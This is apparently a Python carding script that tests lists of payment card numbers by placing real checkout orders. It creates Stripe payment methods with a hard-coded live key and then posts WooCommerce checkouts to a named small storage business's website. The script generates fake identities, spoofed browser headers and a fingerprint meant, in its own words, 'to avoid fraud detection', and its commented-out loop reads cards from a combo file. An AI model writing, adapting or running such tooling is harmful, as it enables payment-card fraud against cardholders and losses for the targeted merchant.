from colorama import Fore, Back, Style, init
from faker import Faker
import requests, re, hashlib
import time, random, string
from datetime import datetime

import os, secrets
import platform
import webbrowser       


fake = Faker("en_US")



def h_ead():
    browsers = ['chrome', 'edge']
    browser = random.choice(browsers)
    version = random.randint(120, 137)
    
    platforms = [
        {"os": "Windows", "ua_os": "Windows NT 10.0; Win64; x64"},
        {"os": "macOS",   "ua_os": "Macintosh; Intel Mac OS X 10_15_7"},
        {"os": "Android", "ua_os": "Linux; Android 14; SM-S918B"},
        {"os": "Linux",   "ua_os": "X11; Linux x86_64"}
    ]
    platform = random.choice(platforms)
    
    # 1. sec-fetch-site (Randomly choose common fetch sites)
    s_st = random.choice(['same-origin', 'same-site', 'cross-site'])
    
    # 2. sec-ch-ua-platform
    s_pf = f'"{platform["os"]}"'
    
    # 3. sec-ch-ua & 4. user-agent (Matched perfectly with OS and Version)
    if browser == 'chrome':
        s_ua = f'"Chromium";v="{version}", "Not(A:Brand";v="24", "Google Chrome";v="{version}"'
        
        u_agent = f"Mozilla/5.0 ({platform['ua_os']}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{version}.0.0.0"
        if platform['os'] == "Android":
            u_agent += " Mobile Safari/537.36"
        else:
            u_agent += " Safari/537.36"
            
    elif browser == 'edge':
        s_ua = f'"Chromium";v="{version}", "Not(A:Brand";v="24", "Microsoft Edge";v="{version}"'
        
        u_agent = f"Mozilla/5.0 ({platform['ua_os']}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{version}.0.0.0"
        if platform['os'] == "Android":
            # Edge on Android uses EdgA
            u_agent += f" Mobile Safari/537.36 EdgA/{version}.0.0.0"
        else:
            u_agent += f" Safari/537.36 Edg/{version}.0.0.0"

   
    return s_ua, s_pf, s_st, u_agent



def generate_fingerprint() -> str:
    """Generate realistic browser fingerprint to avoid fraud detection"""
    # Realistic screen resolutions
    resolutions = [
        "1920x1080",
        "1366x768",
        "1536x864",
        "1440x900",
        "1280x720",
        "2560x1440",
    ]
    # Common timezones
    timezones = [-8, -7, -6, -5, -4, 0, 1, 2, 3, 5.5, 8, 9, 10]
    # Common languages
    languages = ["en-US", "en-GB", "en-CA", "en-AU", "es-ES", "fr-FR", "de-DE", "pt-BR"]
    # Common platforms
    platforms = ["Win32", "MacIntel", "Linux x86_64"]
    # Browser vendors
    vendors = ["Google Inc.", "Apple Computer, Inc.", ""]

    components = [
        str(int(time.time() * 1000)),
        str(random.random()),
        random.choice(resolutions),
        str(random.choice(timezones)),
        random.choice(languages),
        random.choice(platforms),
        random.choice(vendors),
        str(random.randint(1, 16)),  # hardware concurrency (CPU cores)
        str(random.randint(2, 32)),  # device memory GB
        str(random.randint(0, 1)),  # touch support
    ]
    return hashlib.md5("|".join(components).encode()).hexdigest()
    

def get_address():
    valid_locations = [
        {"city": "Los Angeles", "state": "CA", "zipcode": "90001"},
        {"city": "San Francisco", "state": "CA", "zipcode": "94101"},
        {"city": "San Diego", "state": "CA", "zipcode": "92101"},
        {"city": "Sacramento", "state": "CA", "zipcode": "95814"},
        {"city": "New York", "state": "NY", "zipcode": "10001"},
        {"city": "Buffalo", "state": "NY", "zipcode": "14201"},
        {"city": "Albany", "state": "NY", "zipcode": "12201"},
        {"city": "Houston", "state": "TX", "zipcode": "77001"},
        {"city": "Dallas", "state": "TX", "zipcode": "75201"},
        {"city": "Austin", "state": "TX", "zipcode": "73301"},
        {"city": "San Antonio", "state": "TX", "zipcode": "78201"},
        {"city": "Miami", "state": "FL", "zipcode": "33101"},
        {"city": "Orlando", "state": "FL", "zipcode": "32801"},
        {"city": "Tampa", "state": "FL", "zipcode": "33601"},
        {"city": "Tallahassee", "state": "FL", "zipcode": "32301"},
        {"city": "Chicago", "state": "IL", "zipcode": "60601"},
        {"city": "Springfield", "state": "IL", "zipcode": "62701"},
        {"city": "Philadelphia", "state": "PA", "zipcode": "19101"},
        {"city": "Pittsburgh", "state": "PA", "zipcode": "15201"},
        {"city": "Columbus", "state": "OH", "zipcode": "43201"},
        {"city": "Cleveland", "state": "OH", "zipcode": "44101"},
        {"city": "Atlanta", "state": "GA", "zipcode": "30301"},
        {"city": "Savannah", "state": "GA", "zipcode": "31401"},
        {"city": "Seattle", "state": "WA", "zipcode": "98101"},
        {"city": "Olympia", "state": "WA", "zipcode": "98501"},
        {"city": "Boston", "state": "MA", "zipcode": "02101"},
        {"city": "Worcester", "state": "MA", "zipcode": "01601"},
        {"city": "Denver", "state": "CO", "zipcode": "80201"},
        {"city": "Boulder", "state": "CO", "zipcode": "80301"},
        {"city": "Las Vegas", "state": "NV", "zipcode": "89101"},
        {"city": "Reno", "state": "NV", "zipcode": "89501"},
        {"city": "Charlotte", "state": "NC", "zipcode": "28201"},
        {"city": "Raleigh", "state": "NC", "zipcode": "27601"},
        {"city": "Phoenix", "state": "AZ", "zipcode": "85001"},
        {"city": "Tucson", "state": "AZ", "zipcode": "85701"}
    ]

    street_names = [
        "Main St", "Oak St", "Pine St", "Maple Ave", "Cedar Ln", 
        "Elm St", "Washington Blvd", "Lakeview Dr", "Sunset Blvd", "Park Ave",
        "Broadway", "2nd St", "3rd St", "4th St", "5th Ave", 
        "High St", "Broad St", "Cherry St", "Market St", "Court St", 
        "Water St", "Spring St", "Mill St", "School St", "Spruce St", 
        "Walnut St", "Chestnut St", "Cypress Ct", "Highland Ave", "Victoria Pl", 
        "Riverside Dr", "Meadow Ln", "Willow Dr", "Ocean Ave", "Forest Way"
    ]
    
    apt_types = ["Apt", "Unit", "Suite"]

    loc = random.choice(valid_locations)
    street_num = random.randint(10, 9999)
    street_name = random.choice(street_names)
    
    # ပြင်ဆင်ထားသော နေရာ (Variable နာမည် တစ်ခုတည်း raw_street ကို သုံးထားသည်)
    if random.random() > 0.7:
        apt_num = random.randint(1, 500)
        apt_type = random.choice(apt_types)
        raw_street = f"{street_num} {street_name} {apt_type} {apt_num}"
    else:
        raw_street = f"{street_num} {street_name}"
        
    street = "+".join(raw_street.split())
    city = "+".join(loc["city"].split())
    state = "+".join(loc["state"].split())
    zipcode = loc["zipcode"]

    return street, city, state, zipcode    
    
def gen_phone():
   
    excluded_area_codes = [710, 800, 833, 844, 855, 866, 877, 888, 900]
    
    while True:
        area_code = random.randint(200, 999)
    
        if area_code not in excluded_area_codes and str(area_code)[1:] != "11":
            break

  
    while True:
        exchange_code = random.randint(200, 999)
        
        if str(exchange_code)[1:] != "11" and exchange_code != 555:
            break
            
   
    line_number = random.randint(0, 9999)

  
    return f"+1{area_code}{exchange_code}{line_number:04d}"
    
def sripe_sid():
    char = string.ascii_lowercase + string.digits
    s_1 = "".join([random.choice(char) for _ in range(8)])
    s_2 = "".join([random.choice(char) for _ in range(4)])
    s_3 = "".join([random.choice(char) for _ in range(4)])
    s_4 = "".join([random.choice(char) for _ in range(4)])
    s_5 = "".join([random.choice(char) for _ in range(18)])
    ch_1 = "".join([random.choice(char) for _ in range(10)])
    strip_sid = f"{s_1}-{s_2}-{s_3}-{s_4}-{s_5}"
    ai_jet = secrets.token_urlsafe(23)
    return strip_sid, ai_jet


def gen_email():
    eml = [
    "@gmail.com",
    "@yahoo.com",
    "@outlook.com",
    "@proton.com",
    "@hotmail.com",
    "@icloud.com",
    ]
    chas = string.ascii_lowercase + string.digits
    ema = "".join(random.choice(chas) for _ in range(9)) + random.choice(eml)
    return ema

def st_api(name, email, ph1, city, street, zipcode, state, n, cvc, yy, mm, sess_id, con_id, guid, s_mid, s_sid):


    s_ua, s_pf, s_st, u_ag = h_ead()
    headers = {
	    'authority': 'api.stripe.com',
	    'accept': 'application/json',
	    'accept-language': 'en-US,en;q=0.9',
	    'content-type': 'application/x-www-form-urlencoded',
	    'origin': 'https://js.stripe.com',
	    'referer': 'https://js.stripe.com/',
	    'sec-ch-ua': s_ua,
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': s_pf,
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': s_st,
	    'user-agent': u_ag,
	}
	
	
    data = f'billing_details[name]={name}&billing_details[email]={email}&billing_details[phone]={ph1}&billing_details[address][city]={city}&billing_details[address][country]=US&billing_details[address][line1]={street}&billing_details[address][line2]=&billing_details[address][postal_code]={zipcode}&billing_details[address][state]={state}&type=card&card[number]={n}&card[cvc]={cvc}&card[exp_year]={yy}&card[exp_month]={mm}&allow_redisplay=unspecified&payment_user_agent=stripe.js%2F01fea00c60%3B+stripe-js-v3%2F01fea00c60%3B+payment-element%3B+deferred-intent&referrer=https%3A%2F%2Faffordabledowntownstorage.com&time_on_page=97024&client_attribution_metadata[client_session_id]=9e461503-a6fd-4cf9-96ac-474b7a8d9599&client_attribution_metadata[merchant_integration_source]=elements&client_attribution_metadata[merchant_integration_subtype]=payment-element&client_attribution_metadata[merchant_integration_version]=2021&client_attribution_metadata[payment_intent_creation_flow]=deferred&client_attribution_metadata[payment_method_selection_flow]=merchant_specified&client_attribution_metadata[elements_session_id]={sess_id}&client_attribution_metadata[elements_session_config_id]={con_id}&client_attribution_metadata[merchant_integration_additional_elements][0]=payment&guid={guid}&muid={s_mid}&sid={s_sid}&key=pk_live_51ETDmyFuiXB5oUVxaIafkGPnwuNcBxr1pXVhvLJ4BrWuiqfG6SldjatOGLQhuqXnDmgqwRA7tDoSFlbY4wFji7KR0079TvtxNs&_stripe_account=acct_1MBmOgC0W0a56EhF'
	
    r1 = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
    try:
	    pm = r1.json()
	    pm2 = pm.get("id")
	    billi = pm.get("billing_details")
	    addr = billi.get("address")
	    city_1 = addr.get("city")
	    line1 = addr.get("line1")
	    state_1 = addr.get("state")
	    zip = addr.get("postal_code")
	    email_1 = billi.get("email")
	    name_1 = billi.get("name")
	    phone = billi.get("phone")
	    part_1 = name_1.strip().split()
	    n_first = part_1[0]
	    n_last = part_1[1] 
    except:
	    	er = r1.json()['error']['message']
	    	if 'Your card number is incorrect.' in r1.text:
	    		print(Z+f'[ {start_num} ]',P,' ➠➠ 𝐈𝐧𝐜𝐨𝐫𝐫𝐞𝐜𝐭 𝐍𝐮𝐦𝐛𝐞𝐫 ❌ ')
	    	else:
	    			print(er)
    return pm2, city_1, line1, state_1, zip, email_1, phone, n_first, n_last



def aff_api(n_first, n_last, line1, city_1, state_1, zip, phone, email_1, pm2, fip, data_2, s_ua, s_pf, s_st, u_ag, s_mid, s_sid, wp_ss, w_cart, ssid, tk_ai, tk_j, f_tk):


    cookies = {
    'tk_or': '%22%22',
    'tk_r3d': '%22%22',
    'tk_lr': '%22%22',
    '__stripe_mid': s_mid,
    '__stripe_sid': s_sid,
    'woocommerce_items_in_cart': '1',
    'wp_woocommerce_session_b650511dde84b0487d4ab05416ce301d': wp_ss,
    'woocommerce_cart_hash': w_cart,
    'tk_ai': tk_ai,
    'tk_qs': '',
    '__ssid': ssid,
    'tk_ai': f'jetpack%3A{tk_j}',
    }
    
    
    headers = {
    'authority': 'affordabledowntownstorage.com',
    'accept': 'application/json, text/javascript, */*; q=0.01',
    'accept-language': 'en-US,en;q=0.9',
    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
    'origin': 'https://affordabledowntownstorage.com',
    'referer': 'https://affordabledowntownstorage.com/index.php/checkout/',
    'sec-ch-ua': s_ua,
    'sec-ch-ua-mobile': '?1',
    'sec-ch-ua-platform': s_pf,
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': s_st,
    'user-agent': u_ag,
    'x-requested-with': 'XMLHttpRequest',
    }
    params = {
    'wc-ajax': 'checkout',
    }
    
    data = [
    ('wcpay-fraud-prevention-token', f_tk),
    ('billing_first_name', n_first),
    ('billing_last_name', n_last),
    ('billing_company', ''),
    ('billing_country', 'US'),
    ('billing_address_1', line1),
    ('billing_address_2', ''),
    ('billing_city', city_1),
    ('billing_state', state_1),
    ('billing_postcode', zip),
    ('billing_phone', phone),
    ('billing_email', email_1),
    ('order_comments', ''),
    ('payment_method', 'woocommerce_payments'),
    ('wcpay-fraud-prevention-token', f_tk,),
    ('woocommerce-process-checkout-nonce', data_2),
    ('_wp_http_referer', '/?wc-ajax=update_order_review'),
    ('wcpay-fingerprint', fip),
    ('wcpay-payment-method', pm2),
]

    r2 = requests.post('https://affordabledowntownstorage.com/', params=params, cookies=cookies, headers=headers, data=data)
    
    
    try:
        sux = r2.json()
        resu = sux.get("result", "")
        if resu == "success":
            msg2 = f"PAYMENT SUCCESS => {resu}"
        else:
            mess = sux.get("messages", "")
            mda = "".join(mess.strip().split("\n" "\t"))
            msg2 = f"""
            PAYMENT FAILED
            
            Message =>[×] {mda}
            
             """ 
    except Exception as e:
        msg2 = f"Error {e}"
        pass
	
    msg1 = r2.text[:1000]
    return msg1, msg2


#combo= "CCS.txt"
#file=open(f'{combo}',"+r")
#start_num = 0
#for P in file.readlines():
#	start_num += 1
#	n1 = P.split('|')[0]
#	n = "+".join(n1[i:i+4] for i in range(0, len(n1), 4))
#	mm=P.split('|')[1]
#	yy=P.split('|')[2][-2:]
#	cvc=P.split('|')[3].replace('\n', '')
#	P=P.replace('\n', '')
#	email = gen_email()
#	name = fake.first_name_male() + "+" + fake.last_name()
#	ph1 = gen_phone()
#	street, city, state, zipcode = get_address()
#	fip = generate_fingerprint()
#	s_sid, jet_i, ch_1 = sripe_sid()
#	jet_id = "".join(jet_i.split("-" "_" ""))		
#	time.sleep(3)
#	pm2, city_1, line1, state_1, zip, email_1, phone, n_first, n_last = st_api(name, email, ph1, city, street, zipcode, state, n, cvc, yy, mm)
	
	
#	time.sleep(5)
#	msg1 = aff_api(n_first, n_last, line1, city_1, state_1, zip, phone, email_1, pm2, fip, s_sid, jet_id)
	
	

	
	
		
		
		
		
